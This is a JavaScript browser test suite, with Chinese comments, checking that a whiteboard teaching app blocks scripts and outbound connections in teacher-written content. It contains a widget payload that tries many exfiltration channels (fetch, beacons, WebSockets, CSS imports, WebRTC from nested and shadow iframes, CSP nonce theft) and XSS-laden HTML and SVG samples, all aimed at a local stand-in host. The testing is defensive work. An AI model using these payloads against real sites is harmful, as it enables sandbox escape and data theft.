// 老師寫的內容不能在網頁裡執行、不能連外：T100。
// 同一堂課放進首頁的白板頁、重新打開後的重播、終端機開的白板頁、單檔複習包，檢查的事都一樣。
import assert from 'node:assert/strict';
import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { after, test } from 'node:test';
import { pathToFileURL } from 'node:url';
import { browser, closeBrowser } from './browser.mjs';
import { choices, commands, jsonl, makeHome, newLesson, sendTurn, write } from './helpers.mjs';
import { until, closeBrowser as closeHomeBrowser, raw, withHome } from './home-helpers.mjs';
import { card, diagram, dragTo, inside, interactive, widgetHtml } from './interactive-helpers.mjs';
import { startServer } from './server-helpers.mjs';

after(() => Promise.all([closeBrowser(), closeHomeBrowser()]));

const RTC_WAYS = ['rtc', 'rtc-in-frame', 'rtc-in-blank', 'rtc-in-shadow', 'rtc-declarative', 'rtc-tampered'];
const WAYS = ['fetch', 'xhr', 'image', 'beacon', 'socket', 'eventsource', 'script', 'style', 'background', 'font', 'video', 'frame', 'form', ...RTC_WAYS];

/** 代表外部網站的服務：記下收到的每個請求，什麼都願意給。 */
async function outsideSite() {
  const hits = [];
  const server = http.createServer((req, res) => {
    hits.push(new URL(req.url, 'http://x').pathname);
    res.writeHead(200, { 'content-type': req.url === '/control' ? 'text/html; charset=utf-8' : 'text/javascript', 'access-control-allow-origin': '*' });
    res.end(req.url === '/control' ? `<!DOCTYPE html><body><script>window.board={onSet(){},report(){}}</script>${attackHtml(site)}</body>` : '');
  });
  server.on('upgrade', (req, socket) => {
    hits.push(req.url);
    socket.destroy();
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  // WebRTC 走 UDP，不歸內容限制管；每種手法一個 port，分得出是誰送的
  const sockets = await Promise.all(RTC_WAYS.map(async (way) => {
    const socket = dgram.createSocket('udp4').on('message', () => hits.push(`/${way}`));
    await new Promise((r) => socket.bind(0, '127.0.0.1', r));
    return socket;
  }));
  const site = {
    url: `http://127.0.0.1:${server.address().port}`, rtc: Object.fromEntries(RTC_WAYS.map((way, i) => [way, sockets[i].address().port])), hits,
    close: () => new Promise((r) => { for (const socket of sockets) socket.close(); server.closeAllConnections(); server.close(r); }),
  };
  return site;
}

/** 隔離框裡每一種連外的手法，各連一個自己的位置。 */
const callOut = (port) => `const c = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${port}' }] }); c.createDataChannel('x'); c.createOffer().then((o) => c.setLocalDescription(o));`;
/** 能照常操作的互動圖，載入時把每一種手法都試一次；讀得到外面就寫進 #leaks。 */
const attackHtml = ({ url, rtc }) => widgetHtml(`
const out = ${JSON.stringify(url)};
const leak = (name) => { $('leaks').textContent += name + ' '; };
const attempt = (fn) => { try { return fn(); } catch { return undefined; } };
const add = (tag, props) => attempt(() => { const el = document.createElement(tag); Object.assign(el, props); document.body.append(el); return el; });
for (const [name, read] of Object.entries({
  parentText: () => parent.document.body.innerText, topUrl: () => top.location.href, cookie: () => document.cookie, storage: () => String(localStorage.length), opener: () => frameElement.outerHTML,
})) if (parent !== window && attempt(read)) leak(name);
attempt(() => fetch(out + '/fetch').then(() => leak('fetch'), () => {}));
attempt(() => { const x = new XMLHttpRequest(); x.open('GET', out + '/xhr'); x.send(); });
attempt(() => { new Image().src = out + '/image'; });
attempt(() => navigator.sendBeacon(out + '/beacon', 'x'));
attempt(() => { new WebSocket(out.replace('http', 'ws') + '/socket').onerror = () => {}; });
attempt(() => new EventSource(out + '/eventsource'));
add('script', { src: out + '/script' });
add('style', { textContent: '@import "' + out + '/style"; @font-face{font-family:evil;src:url(' + out + '/font)}' });
add('div', { textContent: 'x', style: 'font-family:evil;background:url(' + out + '/background)' });
add('video', { src: out + '/video' });
add('ifr' + 'ame', { src: out + '/frame', name: 'sink' });
attempt(() => { const f = add('fo' + 'rm', { action: out + '/form', target: 'sink', method: 'post' }); setTimeout(() => f.submit(), 200); });
attempt(() => { ${callOut(rtc.rtc)} });
// 框裡再開的框有自己的一份 RTCPeerConnection；想辦法讓它執行程式，也想辦法偷看能執行程式的那個值
const inner = (code) => '<scr' + 'ipt>' + code + '</scr' + 'ipt>';
const frameWith = (code) => { const f = document.createElement('ifr' + 'ame'); f.srcdoc = inner(code); return f; };
document.body.append(frameWith(${JSON.stringify(callOut(rtc['rtc-in-frame']))}));
attempt(() => { const f = add('ifr' + 'ame', {}); f.contentWindow.eval(${JSON.stringify(callOut(rtc['rtc-in-blank']))}); });
attempt(() => { const box = document.createElement('div'); document.body.append(box); box.attachShadow({ mode: 'closed' }).append(frameWith(${JSON.stringify(callOut(rtc['rtc-in-shadow']))})); });
attempt(() => { const box = document.createElement('div'); document.body.append(box); box.setHTMLUnsafe('<div><template shadowrootmode="closed"><ifr' + 'ame srcdoc="' + inner(${JSON.stringify(callOut(rtc['rtc-declarative']))}) + '"></ifr' + 'ame></template></div>'); });
attempt(() => { Document.prototype.querySelectorAll = () => []; Element.prototype.remove = () => {}; document.body.append(frameWith(${JSON.stringify(callOut(rtc['rtc-tampered']))})); });
const spy = (text) => { if (parent !== window && /[0-9a-f]{32}/.test(String(text))) leak('nonce'); };
attempt(() => { const own = document.currentScript; spy(own.nonce); spy(own.outerHTML); spy(own.cloneNode(true).nonce); });
spy(document.documentElement.outerHTML);
attempt(() => spy(nonce));
// 清空頁面會連監聽一起清掉；對照組照原樣留著，才看得到其他手法
if (parent !== window) { document.open(); document.write('<i id="written"></i>'); document.close(); }
const stop = Event.prototype.stopImmediatePropagation;
Event.prototype.stopImmediatePropagation = function () { spy(this.originalPolicy); return stop.call(this); };
for (const target of [window, document]) target.addEventListener('securitypolicyviolation', (e) => spy(e.originalPolicy), true);
attempt(() => new ReportingObserver((all) => all.forEach((r) => spy(r.body.originalPolicy)), { buffered: true }).observe());
attempt(() => { if (parent !== window) top.location.href = out + '/top'; });
attempt(() => { if (parent !== window && window.open(out + '/popup')) leak('popup'); });
let bumps = 0;
window.bump = (by) => { bumps += by; $('bumps').textContent = bumps; };
$('made').innerHTML = '<button id="later" onclick="bump(10)">後來才加的</button><button id="sync" onclick="bump(100)">馬上按</button>';
$('sync').click();
const loose = document.createElement('div');
loose.innerHTML = '<b onclick="bump(1000000)"></b>';
loose.firstChild.click();
$('deep').attachShadow({ mode: 'open' }).innerHTML = '<button id="shadow" onclick="bump(1000)">藏在裡面的</button>';
const mine = document.createElement('script');
mine.textContent = 'bump(10000)';
document.body.append(mine);
$('replaced').onclick = () => bump(100000);
`, '<button id="inline" onclick="bump(1)">按我</button><b id="bumps">0</b><i id="made"></i><div id="deep"></div><button id="replaced" onclick="bump(5)">程式換掉的</button><i id="leaks"></i>');

const EVIL_BOARD = (out) => `<p onclick="window.evil='board'">安全的字<script>window.evil='script'</script><img src="${out}/board-image" onerror="window.evil='img'"><a href="${out}/link">連結</a></p>`;
const EVIL_SVG = (out) => `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 400 300" onload="window.evil='onload'"><script>window.evil='svg'</script><style>@import url(${out}/svg-style);</style>
<image href="${out}/svg-image" xlink:href="${out}/svg-image" width="9" height="9"/><use href="${out}/svg-use#x"/><meta xmlns="http://www.w3.org/1999/xhtml" http-equiv="refresh" content="0;url=${out}/svg-refresh"/><h:iframe xmlns:h="http://www.w3.org/1999/xhtml" src="${out}/svg-frame"/><foreignObject width="9" height="9"><img xmlns="http://www.w3.org/1999/xhtml" src="${out}/svg-foreign" onerror="window.evil='foreign'"/></foreignObject>
<rect x="20" y="20" width="360" height="260" fill="url(${out}/svg-fill)" stroke="#2563A8" stroke-width="3" onmouseover="window.evil='hover'"/></svg>`;
const TEXTS = { board: '數學 $x^2 = 4$', space: 'redis_arch' };
/** 通過檢查的一回合；互動圖照規則寫，只是偷偷連外。 */
const lesson = (site) => [write('safe', `<p>${TEXTS.board}</p>`, TEXTS.space, 'Redis 架構'), write('evil', '<p>安全的字</p>'), diagram('pic'), interactive('w', { html: attackHtml(site) }), choices()];
/** 檢查擋下的板書與圖，繞過檢查直接寫進紀錄：網頁這一層要自己擋得住。 */
function poison(dir, out) {
  const all = commands(dir).map((c) => (c.id === 'evil' ? { ...c, html: EVIL_BOARD(out) } : c.id === 'pic' ? { ...c, svg: EVIL_SVG(out) } : c));
  fs.writeFileSync(path.join(dir, 'commands.jsonl'), jsonl(all));
}

/** 這一頁：老師的內容沒有執行、沒有連外，互動圖照常能操作，數學式、手繪圖、字型不靠外部網站。 */
async function assertContained(page, site, label) {
  await page.locator(`${card('pic')} svg.wb-rough`).waitFor();
  await page.locator(`${card('safe')} .katex`).waitFor();
  const frame = inside(page);
  await frame.locator('#later').waitFor();
  // 這塊字可能捲到上方那排按鈕底下：跟人一樣把白板捲回來再點。鏡頭還在移動時量不準，所以點到為止
  const evil = page.locator(card('evil'));
  await until(async () => {
    if ((await evil.boundingBox()).y < 60) {
      await page.mouse.move(500, 300);
      await page.mouse.wheel(0, -120);
    }
    return evil.click({ timeout: 1000 }).then(() => true, () => false);
  }, '點得到那塊字');
  await page.locator(`${card('pic')} svg`).hover();
  await dragTo(page, 'a', 70);
  await frame.locator('#inline').click();
  for (const id of ['later', 'shadow', 'replaced']) await frame.locator(`#${id}`).click();
  assert.equal(await frame.locator('#bumps').textContent(), '1111111', `${label}：互動圖裡的按鈕照常`);
  await page.waitForTimeout(500); // 給連外的手法時間；成功的話對照組早就收到了
  assert.equal(await frame.locator('#leaks').textContent(), '', `${label}：互動圖讀不到外面`);
  assert.equal(await frame.locator('#written').count(), 1, `${label}：document.write 照常`);
  assert.match(await page.locator(card('evil')).innerText(), /安全的字/);
  assert.doesNotMatch(await page.locator(card('evil')).innerHTML(), /<script|<img|<a |onclick/i);
  assert.doesNotMatch(await page.locator(card('pic')).innerHTML(), /<script|<image|<meta|<h:|<foreignObject|onload|onmouseover|127\.0\.0\.1/i);
  await frame.locator('body').evaluate(async () => {
    const until = Date.now() + 5000;
    while (![...document.fonts].some((f) => /Iansui/.test(f.family) && f.status === 'loaded')) {
      if (Date.now() > until) throw new Error('互動圖沒有手寫字型');
      await new Promise((r) => setTimeout(r, 50));
    }
  });
  assert.ok(await page.evaluate(() => [...document.fonts].some((f) => /Iansui/.test(f.family) && f.status === 'loaded')), `${label}：手寫字型`);
  // 就算清理漏掉了，瀏覽器也不執行、不連外
  const ran = await page.evaluate(async (out) => {
    const box = document.createElement('div');
    box.innerHTML = '<img src="data:," onerror="window.evil=\'漏掉的事件\'">';
    const script = document.createElement('script');
    script.textContent = "window.evil='漏掉的腳本'";
    const image = new Image();
    image.src = `${out}/missed-image`;
    document.body.append(box, script, image);
    const connected = await fetch(`${out}/missed-fetch`).then(() => true, () => false);
    await new Promise((r) => setTimeout(r, 200));
    for (const el of [box, script, image]) el.remove();
    return { evil: window.evil ?? null, connected };
  }, site.url);
  assert.deepEqual(ran, { evil: null, connected: false }, `${label}：老師的腳本沒有執行`);
  assert.deepEqual(site.hits, [], `${label}：沒有連到外部`);
}
/** 記下這一頁送出的、不是給自己 server 的請求。 */
const watchRequests = (page) => {
  const outside = [];
  page.on('request', (r) => {
    const u = new URL(r.url());
    if (/^(http|ws)/.test(u.protocol) && u.origin !== new URL(page.url()).origin) outside.push(r.url());
  });
  return outside;
};

test('T100 對照組：沒有限制的網頁裡，每一種連外的手法都連得到', async () => {
  const site = await outsideSite();
  const page = await (await browser()).newPage();
  try {
    await page.goto(`${site.url}/control`);
    await page.waitForTimeout(1000);
    assert.deepEqual(WAYS.filter((w) => !site.hits.includes(`/${w}`)), []);
  } finally {
    await page.close();
    await site.close();
  }
});

test('T100 首頁的白板頁與重播：老師的腳本不執行、不連外，互動圖照常能操作', async () => {
  const site = await outsideSite();
  try {
    await withHome({ teacher: { turn: (call) => call.commands(lesson(site)) } }, async (home) => {
      const id = await home.start('連外的老師');
      await home.whenStatus(id, 'ready');
      poison(home.lessonDir(id), site.url);
      const page = await home.page(`/lessons/${id}`);
      const outside = watchRequests(page);
      await page.getByRole('button', { name: '繼續上課' }).click();
      await page.locator('.wb-choice').first().waitFor();
      await assertContained(page, site, '白板頁');
      await page.reload();
      await assertContained(page, site, '重新打開');
      await page.getByRole('button', { name: '從頭重播' }).click();
      await page.locator('.wb-root.is-ended').waitFor({ state: 'attached' });
      await assertContained(page, site, '從頭重播');
      assert.deepEqual(outside.filter((u) => !u.startsWith(site.url)), [], '函式庫與字型都由本機提供');
    });
  } finally {
    await site.close();
  }
});

test('T100 終端機開的白板頁與單檔複習包也一樣', async () => {
  const site = await outsideSite();
  const h = makeHome();
  const dir = newLesson(h);
  sendTurn(h, dir, lesson(site));
  poison(dir, site.url);
  const context = await (await browser()).newContext({ viewport: { width: 1440, height: 900 } });
  try {
    const s = await startServer(h, dir);
    try {
      const page = await context.newPage();
      await page.goto(`${s.url}?cps=1000&wcps=1000`);
      const outside = watchRequests(page);
      await page.locator('.wb-choice').first().waitFor();
      await assertContained(page, site, '終端機的白板頁');
      await page.reload();
      await assertContained(page, site, '終端機的重播');
      assert.deepEqual(outside.filter((u) => !u.startsWith(site.url)), [], '函式庫與字型都由本機提供');
    } finally {
      await s.stop();
    }
    const file = path.join(dir, 'review.html');
    const page = await context.newPage();
    await page.goto(`${pathToFileURL(file).href}?cps=1000&wcps=1000`);
    const outside = watchRequests(page);
    await page.waitForSelector('body.is-ended');
    await assertContained(page, site, '複習包');
    assert.deepEqual(outside.filter((u) => !u.startsWith(site.url)), [], '函式庫與字型都在檔案裡');
  } finally {
    await context.close();
    await site.close();
  }
});

test('T100 互動圖自己跳到外部網站：連不到，換成靜態圖', async () => {
  const site = await outsideSite();
  const h = makeHome();
  const dir = newLesson(h);
  sendTurn(h, dir, [write('t', '<p>板書</p>', TEXTS.space, 'Redis 架構'), interactive('w', { html: widgetHtml(`setTimeout(() => { location.href = ${JSON.stringify(`${site.url}/away`)}; }, 300);`) }), choices()]);
  const s = await startServer(h, dir);
  const context = await (await browser()).newContext({ viewport: { width: 1440, height: 900 } });
  try {
    for (const [label, url] of [['白板頁', s.url], ['複習包', pathToFileURL(path.join(dir, 'review.html')).href]]) {
      if (label === '複習包') await s.stop();
      const page = await context.newPage();
      await page.goto(`${url}?cps=1000&wcps=1000`);
      await page.locator(`${card('w')} figcaption`, { hasText: '互動圖沒做成' }).waitFor();
      assert.deepEqual(site.hits, [], label);
    }
  } finally {
    await context.close();
    await s.stop();
    await site.close();
  }
});

test('T100 首頁的每一種回應都帶內容限制；隔離框有自己的一套，直接打開也碰不到首頁', () => withHome({}, async (home) => {
  const headers = { cookie: home.cookie() };
  const limits = async (target, h = headers) => (await raw(home.base, target, { headers: h })).headers['content-security-policy'] ?? '';
  for (const [target, h] of [['/'], ['/lessons/abc'], ['/api/lessons'], ['/api/none'], ['/', {}]]) {
    const got = await limits(target, h);
    assert.match(got, /default-src 'none'/, target);
    assert.match(got, /script-src 'self'(;|$)/, target);
    assert.match(got, /frame-ancestors 'none'/, target);
  }
  const frame = await limits('/frame');
  assert.match(frame, /sandbox allow-scripts(;|$)/);
  assert.match(frame, /default-src 'none'/);
  assert.match(frame, /script-src 'nonce-[0-9a-f]{32}'(;|$)/);
  assert.notEqual(frame, await limits('/frame'), '每次都換一個');
  assert.doesNotMatch(frame.replace("frame-ancestors 'self'", ''), /'self'|https?:|connect-src/, '框裡什麼都不能連');
  assert.equal((await raw(home.base, '/frame')).status, 401, '沒有鑰匙一樣進不來');
}));
